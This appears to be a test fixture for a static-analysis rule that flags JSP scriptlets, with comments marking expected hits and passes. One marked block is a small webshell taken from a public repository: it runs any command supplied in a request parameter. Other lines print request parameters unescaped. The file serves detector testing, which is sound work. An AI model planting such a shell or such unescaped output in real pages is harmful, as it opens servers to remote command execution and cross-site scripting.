<!-- cf. https://github.com/JoyChou93/webshell/blob/4a2f049afe009f9cc061357b002cff78c06d6c43/jsp/cmd.jsp -->
<!-- ok: no-scriptlets -->
<%@ page import="java.util.*,java.io.*"%>
<!-- ruleid: no-scriptlets -->
<% %>
<HTML><BODY> <FORM METHOD="GET" NAME="comments" ACTION="">
<INPUT TYPE="text" NAME="comment">
</FORM> <pre>
<!-- ruleid: no-scriptlets -->
<%
 if ( request.getParameter( "comment" ) != null )
 {
     out.println( "Command: " + request.getParameter( "comment" ) + "<BR>" );
     Process p        = Runtime.getRuntime().exec( request.getParameter( "comment" ) );
 }
 %>
 </pre>
<!-- ok: no-scriptlets -->
<%
/**
 This application is for demonstration use only.
 (c) Copyright Example Corp.
*/
%>
<!-- ok: no-scriptlets -->
<% } %>
<!-- ok: no-scriptlets -->
<%}%>
<!-- ok: no-scriptlets -->
<% } else {%>
<!-- ok: no-scriptlets -->
<%  try { %>
<!-- ok: no-scriptlets -->
<%  } catch (Exception e) { %>
<!-- ok: no-scriptlets -->
<% for (String user:users){ %>
<!-- ruleid: no-scriptlets -->
<%= request.getParameter("q") %>
<!-- ruleid: no-scriptlets -->
<% out.print(error); %>
<!-- ruleid: no-scriptlets -->
<% /* note */ out.println(request.getParameter("x")); %>
<!-- ruleid: no-scriptlets -->
<% if (x) { out.print(request.getParameter("q")); } for (String u : users) { %>
<!-- ruleid: no-scriptlets -->
<% for (String u : getUsers()) { %>
<!-- ruleid: no-scriptlets -->
<option value="<%=user%>"><%=user%></option>
